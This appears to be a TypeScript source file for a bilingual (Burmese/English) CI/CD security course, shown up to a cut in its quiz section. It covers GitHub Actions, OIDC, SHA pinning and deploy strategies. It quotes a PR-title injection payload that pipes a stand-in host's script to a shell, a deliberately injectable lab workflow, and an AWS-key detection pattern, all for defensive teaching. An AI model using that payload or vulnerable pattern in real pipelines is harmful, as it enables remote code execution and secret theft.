import { DiagramStage, type DiagramStageStep } from "../engine/scenes2d/DiagramStage";
import type { CourseTrack } from "./types";

const PIPE_STEPS: DiagramStageStep[] = [
  {
    shortLabel: "1. CI (Verify & Build)",
    tag: "FAST FEEDBACK",
    tagTone: "accent",
    heading: "Continuous Integration: Push/PR → Lint → Unit Tests → Build Artifact → Security Scan",
    bodyMy: "Code push/PR တိုင်းတွင် automated linter, unit tests, static analysis (SAST), နှင့် container vulnerability scan (Trivy) တို့ 100% pass မှသာ merge ခွင့်ပြုသည်။",
    kpis: [{ label: "Goal", value: "Fail Fast on PR" }, { label: "Artifact", value: "Build Once, Promote", tone: "accent" }],
    diffs: [{ kind: "add", symbol: "+", text: "Build-once principle: Staging တွင် test ပြီးသား exact image digest ကိုသာ Prod သို့ promote လုပ်ပါ" }],
  },
  {
    shortLabel: "2. CD (Deliver & Rollback)",
    tag: "SAFE DEPLOY",
    tagTone: "ok",
    heading: "Continuous Delivery/Deployment: Staging → Approval/Smoke → Prod Canary → Auto-Rollback",
    bodyMy: "Staging deploy ပြီး smoke tests အောင်မှ production သို့ Blue-Green သို့ Canary ဖြင့် ဖြည်းဖြည်းချင်း traffic လွှဲပြီး error rate တက်ပါက ချက်ချင်း rollback လုပ်သည်။",
    kpis: [{ label: "Delivery", value: "Manual Prod Gate" }, { label: "Deployment", value: "Full Auto + Rollback", tone: "ok" }],
    diffs: [{ kind: "mod", symbol: "~", text: "Database schema migrations များသည် expand-and-contract (backward-compatible) ဖြစ်ရမည်" }],
  },
];

function CicdPipelineDiagram() {
  return (
    <DiagramStage
      title="CicdPipelineDiagram — End-to-End CI/CD Pipeline Stages"
      sectionRef="CI.1"
      steps={PIPE_STEPS}
      renderDiagram={(step) => (
        <svg viewBox="0 0 760 195" role="img" aria-label="CI/CD pipeline stages">
          {[
            { t: "1. Lint & Test", s: "Unit + SAST", x: 20, hi: step === 0 },
            { t: "2. Build & Scan", s: "OCI + Trivy", x: 205, hi: step === 0 },
            { t: "3. Stage & Smoke", s: "Exact Digest", x: 390, hi: step === 1 },
            { t: "4. Prod Canary", s: "5% -> 100%", x: 575, hi: step === 1 },
          ].map((b, i) => (
            <g key={b.t} transform={`translate(${b.x}, 48)`}>
              <rect width="165" height="92" rx="8" fill="var(--bg-2)" stroke={b.hi ? "var(--accent)" : "var(--line)"} strokeWidth={b.hi ? 2 : 1} />
              <text x="82" y="34" textAnchor="middle" fontSize="12" fontWeight="700" fill="var(--fg)">{b.t}</text>
              <text x="82" y="64" textAnchor="middle" fontFamily="var(--mono)" fontSize="10.5" fill={b.hi ? "var(--accent)" : "var(--fg-2)"}>{b.s}</text>
              {i < 3 ? <line x1="165" y1="46" x2="185" y2="46" stroke="var(--accent)" strokeWidth="2" /> : null}
            </g>
          ))}
        </svg>
      )}
    />
  );
}

const GHA_STEPS: DiagramStageStep[] = [
  {
    shortLabel: "1. Workflow Structure",
    tag: "YAML",
    tagTone: "ok",
    heading: ".github/workflows/*.yml: on: -> permissions: -> jobs: -> steps:",
    bodyMy: "Job တိုင်းသည် fresh ephemeral runner VM (`ubuntu-latest`) ပေါ်တွင် parallel run ပြီး `needs: [test]` ဖြင့် dependency order သတ်မှတ်ကာ `concurrency:` ဖြင့် stale runs များ cancel လုပ်နိုင်သည်။",
    kpis: [{ label: "Isolation", value: "Fresh Runner per Job", tone: "ok" }, { label: "Deps", value: "needs: [lint, test]" }],
    diffs: [{ kind: "add", symbol: "+", text: "Least privilege အတွက် top-level `permissions: contents: read` အမြဲသတ်မှတ်ပါ" }],
  },
];

function GhaWorkflowDiagram() {
  return (
    <DiagramStage
      title="GhaWorkflowDiagram — GitHub Actions Jobs, Matrix & Concurrency"
      sectionRef="CI.2"
      steps={GHA_STEPS}
      renderDiagram={() => (
        <svg viewBox="0 0 760 190" role="img" aria-label="GitHub Actions workflow execution">
          {[
            { t: "on: [push, PR]", s: "permissions: read", x: 24 },
            { t: "jobs: test (matrix)", s: "Parallel Runners", x: 274 },
            { t: "jobs: deploy", s: "needs: [test] + env", x: 524 },
          ].map((b, i) => (
            <g key={b.t} transform={`translate(${b.x}, 48)`}>
              <rect width="212" height="92" rx="8" fill="var(--bg-2)" stroke="var(--accent)" strokeWidth="1.8" />
              <text x="106" y="34" textAnchor="middle" fontFamily="var(--mono)" fontSize="12" fontWeight="700" fill="var(--fg)">{b.t}</text>
              <text x="106" y="64" textAnchor="middle" fontFamily="var(--mono)" fontSize="11" fill="var(--accent)">{b.s}</text>
              {i < 2 ? <line x1="212" y1="46" x2="250" y2="46" stroke="var(--accent)" strokeWidth="2" /> : null}
            </g>
          ))}
        </svg>
      )}
    />
  );
}

const CISEC_STEPS: DiagramStageStep[] = [
  {
    shortLabel: "1. OIDC & Pinning",
    tag: "ZERO STATIC KEYS",
    tagTone: "ok",
    heading: "OIDC Short-Lived Tokens + SHA-Pinned Actions + Zero Script Injection",
    bodyMy: "AWS long-lived access keys များ GitHub Secrets ထဲ မသိမ်းဘဲ **OIDC (`id-token: write`)** ဖြင့် temporary STS credentials ယူပါ; third-party actions များကို full 40-char commit SHA ဖြင့် pin လုပ်ပါ။",
    kpis: [{ label: "Cloud Auth", value: "OIDC (No Static Keys)", tone: "ok" }, { label: "Injection", value: "Env Var, Not ${{ }}" }],
    diffs: [{ kind: "err", symbol: "!", text: "run: ထဲတွင် ${{ github.event.pull_request.title }} တိုက်ရိုက်မထည့်ပါနှင့် (command injection!) — env: မှတစ်ဆင့် ဖတ်ပါ" }],
  },
];

function CicdSecurityDiagram() {
  return (
    <DiagramStage
      title="CicdSecurityDiagram — CI/CD Supply-Chain Security (OIDC & Injection Prevention)"
      sectionRef="CI.3"
      steps={CISEC_STEPS}
      renderDiagram={() => (
        <svg viewBox="0 0 760 190" role="img" aria-label="CI/CD OIDC and supply chain security">
          {[
            { t: "GitHub Runner", s: "OIDC JWT (id-token)", x: 24 },
            { t: "AWS STS", s: "AssumeRoleWithWebId", x: 274 },
            { t: "15-Min Temp Creds", s: "Zero Static Keys!", x: 524 },
          ].map((b, i) => (
            <g key={b.t} transform={`translate(${b.x}, 48)`}>
              <rect width="212" height="92" rx="8" fill="var(--bg-2)" stroke="var(--accent)" strokeWidth="1.8" />
              <text x="106" y="34" textAnchor="middle" fontSize="12.5" fontWeight="700" fill="var(--fg)">{b.t}</text>
              <text x="106" y="64" textAnchor="middle" fontFamily="var(--mono)" fontSize="11" fill="var(--accent)">{b.s}</text>
              {i < 2 ? <line x1="212" y1="46" x2="250" y2="46" stroke="var(--accent)" strokeWidth="2" /> : null}
            </g>
          ))}
        </svg>
      )}
    />
  );
}

const DEPLOY_STEPS: DiagramStageStep[] = [
  {
    shortLabel: "1. Blue-Green",
    tag: "INSTANT SWITCH",
    tagTone: "accent",
    heading: "Blue-Green: Green (v2) အပြည့်အစုံ Test ပြီးမှ Load Balancer ကို 100% ကူးပြောင်းသည်",
    bodyMy: "Rollback လုပ်လိုလျှင် LB target ကို Blue (v1) သို့ စက္ကန့်ပိုင်းအတွင်း ပြန်လှည့်ရုံသာဖြစ်သော်လည်း deploy ချိန်တွင် compute capacity ၂ ဆ လိုအပ်သည်။",
    kpis: [{ label: "Rollback", value: "Instant LB Switch", tone: "accent" }, { label: "Cost", value: "2x Compute During Cutover" }],
    diffs: [{ kind: "add", symbol: "+", text: "Zero-downtime deploy နှင့် instant rollback အတွက် အကောင်းဆုံးဖြစ်သည်" }],
  },
  {
    shortLabel: "2. Canary Release",
    tag: "GRADUAL RISK",
    tagTone: "ok",
    heading: "Canary: 5% -> 25% -> 100% Traffic ဖြည်းဖြည်းချင်း လွှဲ၍ Error Rate စောင့်ကြည့်သည်",
    bodyMy: "Production traffic 5% ကိုသာ v2 သို့ အရင်ပို့၍ 5xx error rate နှင့် p99 latency ပုံမှန်ဖြစ်မှ 25% → 100% တိုးသွားသဖြင့် blast radius အနည်းဆုံးဖြစ်သည်။",
    kpis: [{ label: "Blast Radius", value: "5% Only", tone: "ok" }, { label: "Gate", value: "5xx & p99 Metrics" }],
    diffs: [{ kind: "mod", symbol: "~", text: "Metrics threshold ကျော်လျှင် automated rollback trigger လုပ်နိုင်သည်" }],
  },
];

function DeployStrategyDiagram() {
  return (
    <DiagramStage
      title="DeployStrategyDiagram — Blue-Green vs Canary Progressive Delivery"
      sectionRef="CI.4"
      steps={DEPLOY_STEPS}
      renderDiagram={(step) => (
        <svg viewBox="0 0 760 190" role="img" aria-label="Blue-green versus canary deployment">
          <g transform="translate(24, 34)">
            <rect width="340" height="122" rx="8" fill="var(--bg-2)" stroke={step === 0 ? "var(--accent)" : "var(--line)"} strokeWidth={step === 0 ? 2 : 1} />
            <text x="170" y="34" textAnchor="middle" fontSize="13" fontWeight="700" fill="var(--fg)">Blue-Green Deployment</text>
            <text x="170" y="70" textAnchor="middle" fontFamily="var(--mono)" fontSize="12" fill="var(--accent)">LB ──▶ Green v2 (100%) | Blue v1 Standby</text>
            <text x="170" y="100" textAnchor="middle" fontSize="11.5" fill="var(--fg-2)">Instant cutover &amp; instant rollback</text>
          </g>
          <g transform="translate(396, 34)">
            <rect width="340" height="122" rx="8" fill="var(--bg-2)" stroke={step === 1 ? "var(--accent)" : "var(--line)"} strokeWidth={step === 1 ? 2 : 1} />
            <text x="170" y="34" textAnchor="middle" fontSize="13" fontWeight="700" fill="var(--fg)">Canary Deployment</text>
            <text x="170" y="70" textAnchor="middle" fontFamily="var(--mono)" fontSize="12" fill="var(--accent)">LB ──▶ v1 (95%) + v2 (5% -&gt; 100%)</text>
            <text x="170" y="100" textAnchor="middle" fontSize="11.5" fill="var(--fg-2)">Minimal blast radius · Metric-gated</text>
          </g>
        </svg>
      )}
    />
  );
}

const CI_HARDEN_STEPS: DiagramStageStep[] = [
  {
    shortLabel: "1. Hardened Runner & Pinning",
    tag: "SUPPLY CHAIN",
    tagTone: "danger",
    heading: "Zero Static Keys (OIDC) + 40-char Commit SHA Pinning + Protected Prod Environments",
    bodyMy: "Third-party Action များကို `@v4` (mutable tag) အစား 40-character full commit SHA (`@b4ffde65...`) ဖြင့် pin လုပ်ပါ။ `pull_request_target` ဖြင့် fork PR code ကို checkout လုပ် run ခြင်းကို လုံးဝရှောင်ပါ။",
    kpis: [{ label: "Actions", value: "Pin 40-char SHA", tone: "danger" }, { label: "Prod Gate", value: "Required Reviewers" }],
    diffs: [{ kind: "err", symbol: "!", text: "pull_request_target + checkout(pr.head.sha) သည် repository secrets အားလုံးကို fork attacker ထံ ပေါက်ကြားစေသည်!" }],
  },
  {
    shortLabel: "2. Automated Security Gates",
    tag: "DEVSECOPS",
    tagTone: "ok",
    heading: "Secret Scan (Gitleaks) → SAST (Semgrep/CodeQL) → SCA/Trivy → SLSA Provenance Attestation",
    bodyMy: "Pipeline တိုင်းတွင် leaked secrets, vulnerable dependencies (CVE), နှင့် container misconfigurations များကို merge မဖြစ်မီ block လုပ်ပြီး production artifact ကို SLSA provenance signature ဖြင့် sign လုပ်သည်။",
    kpis: [{ label: "Scanners", value: "Gitleaks + CodeQL + Trivy", tone: "ok" }, { label: "Integrity", value: "SLSA / Cosign" }],
    diffs: [{ kind: "add", symbol: "+", text: "GitHub Environments တွင် production deploy မတိုင်မီ 2 reviewers + branch policy (`main` only) ကန့်သတ်ထားပါ" }],
  },
];

function CicdHardeningDiagram() {
  return (
    <DiagramStage
      title="CicdHardeningDiagram — End-to-End CI/CD Supply-Chain Security Hardening"
      sectionRef="CI.6"
      steps={CI_HARDEN_STEPS}
      renderDiagram={(step) => (
        <svg viewBox="0 0 760 195" role="img" aria-label="CI/CD supply chain security hardening gates">
          {[
            { t: "1. Pin & Isolate", s: "40-char SHA · OIDC", x: 20, hi: step === 0 },
            { t: "2. Secret & SAST", s: "Gitleaks + CodeQL", x: 205, hi: step === 1 },
            { t: "3. Image & SBOM", s: "Trivy + Cosign", x: 390, hi: step === 1 },
            { t: "4. Prod Gate", s: "Env Approval + main", x: 575, hi: step === 0 },
          ].map((b, i) => (
            <g key={b.t} transform={`translate(${b.x}, 48)`}>
              <rect width="165" height="92" rx="8" fill="var(--bg-2)" stroke={b.hi ? "var(--accent)" : "var(--line)"} strokeWidth={b.hi ? 2 : 1} />
              <text x="82" y="34" textAnchor="middle" fontSize="11.5" fontWeight="700" fill="var(--fg)">{b.t}</text>
              <text x="82" y="64" textAnchor="middle" fontFamily="var(--mono)" fontSize="10.5" fill={b.hi ? "var(--accent)" : "var(--fg-2)"}>{b.s}</text>
              {i < 3 ? <line x1="165" y1="46" x2="185" y2="46" stroke="var(--accent)" strokeWidth="2" /> : null}
            </g>
          ))}
        </svg>
      )}
    />
  );
}

export const CICD_COURSE: CourseTrack = {
  id: "cicd",
  number: "04",
  slug: "cicd",
  titleEn: "CI/CD Pipelines (Beginner to Advanced)",
  titleMy: "CI/CD အခြေခံနှင့် ပထမဆုံး GitHub Action မှ Build-Once Artifacts, OIDC, Canary & DevSecOps အထိ",
  referenceBook: "Continuous Delivery (Humble & Farley) & GitHub Actions Docs",
  subtitleMy: "Manual deploy မှ Automated CI/CD သို့ ကူးပြောင်းနည်း အခြေခံမှစ၍ GitHub Actions YAML, OIDC zero-static-key security, Canary/Blue-Green deploy နှင့် Supply-Chain Hardening အထိ။",
  modules: [
    {
      id: "ci-m0",
      code: "CI.0",
      level: "Beginner",
      titleEn: "CI/CD Fundamentals & Your First GitHub Action",
      titleMy: "CI/CD ဆိုတာဘာလဲ၊ Manual Deploy ပြဿနာများနှင့် ပထမဆုံး GitHub Actions Workflow",
      summaryMy: "Developer တိုင်း ကိုယ့်စက်ပေါ်မှာ အလုပ်လုပ်ပေမယ့် server ပေါ်တင်မှ crash ဖြစ်တတ်သော \"works on my machine\" ပြဿနာကို **Continuous Integration** နှင့် automated deployment pipelines များက အပြီးတိုင် ဖြေရှင်းပေးသည်။",
      deepDiveMy: [
        "**Why Manual Deploy Fails:** လူကိုယ်တိုင် SSH ဝင်ပြီး `git pull` + restart လုပ်ခြင်းသည် steps မေ့တတ်ခြင်း၊ tests မစစ်ဘဲ တင်မိခြင်း၊ နှင့် audit log မရှိခြင်းတို့ ဖြစ်စေသည်။",
        "**Anatomy of a GitHub Actions Workflow:** `.github/workflows/ci.yml` ဖိုင်ထဲတွင် (1) `on:` (Trigger: `push`, `pull_request`), (2) `jobs:` (Parallel runs), (3) `runs-on:` (Fresh cloud **Runner** VM), နှင့် (4) `steps:` (Checkout + Shell commands) ဟူ၍ အဆင့် ၄ ဆင့်သာ ပါဝင်သည်။",
        "**Exit Codes Drive Everything:** Pipeline step တစ်ခု၏ command က exit code `0` ပြန်လျှင် green check (PASS) ဖြစ်ပြီး၊ non-zero (`1`) ပြန်လျှင် pipeline ချက်ချင်း ရပ်တန့်ကာ buggy code ကို `main` သို့ merge မဖြစ်အောင် တားဆီးပေးသည်။",
      ],
      commands: [
        { cmd: "mkdir -p .github/workflows && cat <<'EOF' > .github/workflows/ci.yml\nname: CI\non: [push, pull_request]\npermissions:\n  contents: read\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - run: echo 'Running automated tests...'\nEOF", noteMy: "အခြေခံအကျဆုံး least-privilege GitHub Actions workflow ဖိုင် ဖန်တီးခြင်း" },
      ],
      beyondMy: "Beginner အနေဖြင့် CI workflow ကို ရေးပြီးသည်နှင့် GitHub Branch Protection Rules တွင် ထို `test` job ကို **Required Status Check** အဖြစ် ချိတ်ထားပါ — သို့မှသာ test fail နေသော PR ကို မတော်တဆ merge မလုပ်မိမည်။",
      keyPointsMy: [
        "CI automates lint, test, and build on every Push and Pull Request on a clean ephemeral Runner.",
        "Every step succeeds on exit code `0` and blocks merge on any non-zero exit code.",
        "Start simple: `.github/workflows/ci.yml` with `permissions: contents: read` + checkout + test.",
      ],
    },
    {
      id: "ci-m1",
      code: "CI.1",
      level: "Intermediate",
      titleEn: "CI/CD Pipeline Design & Build-Once Artifacts",
      titleMy: "Continuous Integration vs Delivery vs Deployment",
      summaryMy: "Code commit မှ production release အထိ manual human errors များကို ဖယ်ရှား၍ fast feedback နှင့် repeatable deployments ပေးသော automated pipeline architecture ဖြစ်သည်။",
      diagram: () => <CicdPipelineDiagram />,
      deepDiveMy: [
        "**Build Once, Deploy Many:** Staging နှင့် Production တွင် code ကို ၂ ခါ ပြန် build မလုပ်ဘဲ exact immutable artifact/image digest (`@sha256:...`) ကိုသာ environment config ပြောင်း၍ promote လုပ်ရသည်။",
        "**Fastest Checks First:** Syntax lint (5s) → Unit tests (30s) → Integration/Build (2m) → Security scan အစဉ်အတိုင်း စီထားမှ developer feedback မြန်ဆန်မည်။",
      ],
      keyPointsMy: [
        "Build once, promote the exact immutable artifact digest across environments.",
        "Continuous Delivery has a manual prod gate; Continuous Deployment deploys automatically.",
      ],
    },
    {
      id: "ci-m2",
      code: "CI.2",
      level: "Intermediate",
      titleEn: "GitHub Actions Workflows, Permissions & Concurrency",
      titleMy: "Workflow YAML, Least-Privilege Permissions, Caching & Matrix Testing",
      summaryMy: "`.github/workflows/*.yml` တွင် ephemeral runners, `needs:` DAG ordering, `concurrency:` cancel-in-progress, နှင့် `permissions:` hardening တို့ကို စနစ်တကျ ရေးသားနည်း။",
      diagram: () => <GhaWorkflowDiagram />,
      deepDiveMy: [
        "Top-level တွင် `permissions: { contents: read }` ထားပြီး deploy job တစ်ခုတည်းတွင်သာ လိုအပ်သော `id-token: write` ကို ဖွင့်ပေးပါ။",
        "`concurrency: { group: ${{ github.workflow }}-${{ github.ref }}, cancel-in-progress: true }` ဖြင့် PR push အသစ်လာတိုင်း run ဟောင်းကို auto-cancel လုပ်၍ runner minutes ချွေတာနိုင်သည်။",
      ],
      keyPointsMy: [
        "Set `permissions: contents: read` globally and grant write scopes only per-job.",
        "Use `needs:` to chain jobs and `concurrency:` to cancel stale PR runs.",
      ],
    },
    {
      id: "ci-m3",
      code: "CI.3",
      level: "Advanced",
      titleEn: "CI/CD Supply-Chain Security (OIDC & Injection Defense)",
      titleMy: "OIDC Short-Lived Cloud Auth, Action SHA Pinning & Script Injection Prevention",
      summaryMy: "CI/CD pipelines များသည် production deploy ခွင့်ရှိသောကြောင့် attackers များ၏ ထိပ်တန်းပစ်မှတ်ဖြစ်သည်။ OIDC, SHA pinning, နှင့် untrusted input sanitization တို့သည် မဖြစ်မနေ လိုအပ်သည်။",
      diagram: () => <CicdSecurityDiagram />,
      deepDiveMy: [
        "AWS/GCP deploy အတွက် static `AWS_ACCESS_KEY_ID` မသိမ်းဘဲ **OIDC (`id-token: write`)** ဖြင့် 15-minute temporary STS token ယူပါ။",
        "`uses: actions/checkout@<40-char-sha>` ဖြင့် third-party actions များကို mutable tag (`@v4`) အစား immutable commit SHA ဖြင့် pin လုပ်ပါ။",
        "**Script Injection Prevention:** `run: echo \"${{ github.event.pull_request.title }}\"` ဟု တိုက်ရိုက်မရေးရ (PR title ထဲ `\"; curl evil.sh | sh #` ထည့်၍ RCE ဖြစ်နိုင်) — `env: PR_TITLE: ${{ ... }}` မှတစ်ဆင့် `\"$PR_TITLE\"` ဟု quote လုပ်ဖတ်ပါ။",
      ],
      warningMy: "Never interpolate untrusted GitHub event fields (`pr.title`, `issue.body`, `head_ref`) directly inside a `run:` shell block — always pass them through `env:` variables!",
      keyPointsMy: [
        "Replace static cloud keys with OIDC federation (`id-token: write`).",
        "Pass untrusted event strings through `env:` to eliminate shell command injection.",
      ],
    },
    {
      id: "ci-m4",
      code: "CI.4",
      level: "Advanced",
      titleEn: "Deployment Strategies & Safe Rollbacks",
      titleMy: "Rolling, Blue-Green, Canary Releases နှင့် Backward-Compatible DB Migrations",
      summaryMy: "Production deploy တိုင်းသည် zero-downtime ဖြစ်ရမည်ဖြစ်ပြီး ပြဿနာတက်ပါက စက္ကန့်ပိုင်းအတွင်း rollback ပြန်လုပ်နိုင်ရမည်။",
      diagram: () => <DeployStrategyDiagram />,
      deepDiveMy: [
        "**Rolling:** Instances များကို အသုတ်လိုက် အစားထိုးသည် (cost သက်သာသော်လည်း v1 နှင့် v2 ခေတ္တအတူ run နေမည်)။",
        "**Blue-Green:** Green (v2) အပြည့်အစုံ ready ဖြစ်မှ LB switch လုပ်၍ instant rollback ရသည်။",
        "**Canary:** Traffic 5% → 25% → 100% ဖြည်းဖြည်းလွှဲပြီး error rate / p99 latency စောင့်ကြည့်သည်။",
      ],
      keyPointsMy: [
        "Canary minimizes blast radius; Blue-Green gives instant LB cutover and rollback.",
        "Always make DB schema changes backward-compatible (expand-and-contract) so rollback works.",
      ],
    },
    {
      id: "ci-m5",
      code: "CI.5",
      level: "Advanced",
      titleEn: "Artifact Registries, Semantic Versioning & Rollback Drills",
      titleMy: "Immutable Artifacts (GHCR/ECR), SemVer Tagging & Automated Rollback Verification",
      summaryMy: "Production release တိုင်းသည် ဘယ် Git commit SHA မှ ထွက်လာသလဲ 100% trace လိုက်နိုင်ရမည်ဖြစ်ပြီး၊ rollback procedure ကို incident မဖြစ်ခင်ကတည်းက ပုံမှန် drill စမ်းသပ်ထားရမည်။",
      deepDiveMy: [
        "**Semantic Versioning (`vMAJOR.MINOR.PATCH`):** Breaking API change = MAJOR, backward-compatible feature = MINOR, bugfix = PATCH။ Container image များကို `v1.4.2` + `sha-a1b2c3d` နှစ်မျိုးလုံး tag တွဲတင်ပြီး immutable tag retention ဖွင့်ပါ။",
        "**Artifact Promotion:** Dev/Staging တွင် စမ်းပြီးသော exact `@sha256:...` digest ကိုသာ Production deploy manifest ထဲ ထည့်ပါ (rebuilding from source during prod deploy သည် dependency drift ဖြစ်စေသည်)။",
        "**Rollback Drill:** Rollback ကို စာရွက်ပေါ်မှာသာ မထားဘဲ staging တွင် `v2 -> v1` rollback + database backward-compatibility ကို ပုံမှန် စမ်းသပ်ပါ။",
      ],
      keyPointsMy: [
        "Tag immutable releases with both SemVer (`v1.4.2`) and exact Git commit SHA.",
        "Promote the tested artifact digest across environments instead of rebuilding for production.",
        "Test rollback paths regularly; an untested rollback plan fails during outages.",
      ],
    },
    {
      id: "ci-m6",
      code: "CI.6",
      level: "Advanced",
      titleEn: "CI/CD Supply-Chain Security Hardening (DevSecOps)",
      titleMy: "SHA Action Pinning, pull_request_target Trap, SAST/DAST/Secret Gates, SLSA & Protected Envs",
      summaryMy: "Modern supply-chain attacks (SolarWinds, Codecov, tj-actions) များသည် CI/CD pipelines များကို တိုက်ရိုက်ပစ်မှတ်ထားသည်။ Production pipelines တိုင်းတွင် အောက်ပါ hardening controls များ မဖြစ်မနေ ပါဝင်ရမည်။",
      diagram: () => <CicdHardeningDiagram />,
      deepDiveMy: [
        "**40-Char Commit SHA Pinning:** Third-party GitHub Actions များကို `@v4` (tag ကို attacker က ပြန်ရွှေ့နိုင်) အစား `uses: actions/checkout@<40-char-sha> # v4.2.2` ဖြင့် pin လုပ်ပြီး Dependabot/Renovate ဖြင့် auto-update လုပ်ပါ။",
        "**`pull_request_target` Pwn Request Trap:** `pull_request_target` သည် base repo ၏ write token နှင့် secrets များကို ရရှိသဖြင့် fork PR code ကို checkout လုပ်၍ `npm install` / `make` run မိပါက secrets အားလုံး ခိုးယူခံရမည် — untrusted PRs အတွက် `pull_request` (read-only, no secrets) ကိုသာ သုံးပါ။",
        "**Layered Security Gates:** (1) Secret Scanning (`gitleaks`/`trufflehog`), (2) SAST (`CodeQL`/`Semgrep`), (3) SCA & Container CVE Scan (`Trivy` with `--exit-code 1 --severity CRITICAL,HIGH`), (4) SLSA Provenance / Cosign image signing။",
        "**Protected Environments & Ephemeral Runners:** GitHub `production` environment တွင် `Required reviewers`, `Deployment branches: main only`, နှင့် self-hosted runners သုံးပါက ephemeral (single-job auto-destroy) + egress firewall ခံထားပါ။",
      ],
      warningMy: "Never combine `on: pull_request_target` with checking out and executing untrusted PR head code (`github.event.pull_request.head.sha`) — this is the #1 CI/CD secret exfiltration vulnerability!",
      keyPointsMy: [
        "Pin third-party actions to full 40-char commit SHAs, not mutable version tags.",
        "Never execute untrusted fork code under `pull_request_target` with access to repo secrets.",
        "Enforce Gitleaks + SAST + Trivy CVE gates, SLSA provenance, and Protected Production Environments.",
      ],
    },
  ],
  traces: [
    {
      id: "trace.cicd.audit",
      command: "grep -nE 'permissions:|id-token:|github\\.event\\.' .github/workflows/ci.yml",
      sectionRef: "CI.3",
      steps: [
        {
          layer: "user",
          whatMy: "Workflow security audit သည် least-privilege `permissions:`, OIDC `id-token: write`, နှင့် `run:` block ထဲ untrusted `${{ github.event.* }}` script injection မပါကြောင်း စစ်ဆေးသည်။",
          whyMy: "CI/CD supply-chain vulnerabilities များကို PR review အဆင့်ကတည်းက ဖမ်းနိုင်ရန်။",
          verifyWith: "grep -n 'permissions:' .github/workflows/*.yml",
          beyondBook: false,
        },
      ],
    },
  ],
  labs: [
    {
      id: "LC.1",
      titleMy: "Fix GitHub Actions Command Injection & Least-Privilege Permissions",
      sectionRefs: ["CI.2", "CI.3"],
      tier: "A",
      requires: [],
      simulatedFallback: false,
      steps: [
        {
          id: "LC.1.1",
          titleMy: "Vulnerable Workflow YAML မှ Script Injection နှင့် Static AWS Keys ကို OIDC + env: ဖြင့် ပြင်ဆင်ပါ",
          setup: "rm -rf /tmp/lt_ci_1 && mkdir -p /tmp/lt_ci_1 && cat <<'EOF' > /tmp/lt_ci_1/ci.yml\nname: CI\non: [pull_request]\njobs:\n  check:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo \"${{ github.event.pull_request.title }}\"\nEOF",
          command: "cat <<'EOF' > /tmp/lt_ci_1/ci.yml\nname: CI\non: [pull_request]\npermissions:\n  contents: read\njobs:\n  check:\n    runs-on: ubuntu-latest\n    steps:\n      - env:\n          PR_TITLE: ${{ github.event.pull_request.title }}\n        run: printf '%s\\n' \"$PR_TITLE\"\nEOF\ngrep -E 'contents: read|PR_TITLE:' /tmp/lt_ci_1/ci.yml",
          runAs: "user",
          risk: "modifies-files",
          needsNetwork: false,
          predictPromptMy: "Workflow YAML တွင် `contents: read` နှင့် `env: PR_TITLE` မှတစ်ဆင့် safe quoting သုံးထားကြောင်း အတည်ပြုနိုင်မည်လား။",
          expect: [
            { kind: "contains", value: "contents: read", hintMy: "Least-privilege permissions ပါဝင်ရမည်။" },
            { kind: "contains", value: "PR_TITLE:", hintMy: "Untrusted input ကို env: မှတစ်ဆင့် ပို့ရမည်။" },
          ],
          traceId: "trace.cicd.audit",
          animation: { scene: "QuotingPlayground", phases: ["shell-parse", "state-diff", "evidence"] },
          cleanup: ["rm -rf /tmp/lt_ci_1"],
          capturedOn: "Rocky Linux 9/10",
          beyondBook: false,
        },
      ],
    },
    {
      id: "LC.2",
      titleMy: "Build Automated CI Quality & Secret-Leak Gate Script (Exit Code Driven)",
      sectionRefs: ["CI.1", "CI.4"],
      tier: "A",
      requires: [],
      simulatedFallback: false,
      steps: [
        {
          id: "LC.2.1",
          titleMy: "AWS Secret Pattern ပါနေလျှင် Pipeline ကို Fail (Exit 1) ဖြစ်စေသော CI Gate Script စမ်းသပ်ပါ",
          setup: "rm -rf /tmp/lt_ci_2 && mkdir -p /tmp/lt_ci_2 && printf 'AWS_KEY=AKIAIOSFODNN7EXAMPLE\\n' > /tmp/lt_ci_2/app.env",
          command: "if grep -qE 'AKIA[0-9A-Z]{16}' /tmp/lt_ci_2/app.env; then echo 'GATE_BLOCKED_SECRET'; fi && sed -i '/AKIA/d' /tmp/lt_ci_2/app.env && (! grep -qE 'AKIA[0-9A-Z]{16}' /tmp/lt_ci_2/app.env) && echo 'GATE_PASS'",
          runAs: "user",
          risk: "modifies-files",
          needsNetwork: false,
          predictPromptMy: "Secret key ရှိနေချိန် `GATE_BLOCKED_SECRET` ထွက်ပြီး ဖယ်ရှားပြီးနောက် `GATE_PASS` ထွက်မည်လား။",
          expect: [
            { kind: "contains", value: "GATE_BLOCKED_SECRET", hintMy: "Secret scanner gate က AKIA pattern ကို ဖမ်းမိရမည်။" },
            { kind: "contains", value: "GATE_PASS", hintMy: "Secret ဖယ်ပြီးနောက် gate pass ဖြစ်ရမည်။" },
          ],
          traceId: "trace.cicd.audit",
          animation: { scene: "TestCommandFlow", phases: ["shell-parse", "state-diff", "evidence"] },
          cleanup: ["rm -rf /tmp/lt_ci_2"],
          capturedOn: "Rocky Linux 9/10",
          beyondBook: false,
        },
      ],
    },
  ],
  quizzes: [
    {
      id: "QCI.1",
      type: "spot-the-bug",
      conceptIds: ["ch11.quoting-intro"],
      sectionRef: "CI.3",
      promptMy: "GitHub Actions workflow တွင် `run: echo \"${{ github.event.pull_request.title }}\"` ဟု ရေးထားခြင်းသည် မည်သည့် critical vulnerability ဖြစ်သနည်း။",
      options: [
        "Shell Command Injection (attacker က PR title ထဲ malicious shell commands ထည့်၍ runner ပေါ် RCE လုပ်နိုင်သည် — env: မှတစ်ဆင့် ဖတ်ရမည်)",
        "YAML indentation warning သာဖြစ်သည်",
        "Runner disk full ဖြစ်စေသည်",
        "Git merge conflict ဖြစ်စေသည်"
      ],
      answer: "Shell Command Injection (attacker က PR title ထဲ malicious shell commands ထည့်၍ runner ပေါ် RCE လုပ်နိုင်သည် — env: မှတစ်ဆင့် ဖတ်ရမည်)",
      explainMy: "`${{ ... }}` expression သည် shell script မ run မီ raw text substitution ဖြစ်သွားသဖြင့် untrusted inputs များကို `env:` မှတစ်ဆင့် `\"$VAR\"` ဖြင့်သာ ဖတ်ရသည်။",
      distractorWhyMy: {
        "YAML indentation warning သာဖြစ်သည်": "High-severity Remote Code Execution (RCE) vulnerability ဖြစ်သည်။",
        "Runner disk full ဖြစ်စေသည်": "Disk usage နှင့် မဆိုင်ပါ။",
        "Git merge conflict ဖြစ်စေသည်": "Security injection bug ဖြစ်သည်။"
      },
      difficulty: "core",
    },
    {
      id: "QCI.2",
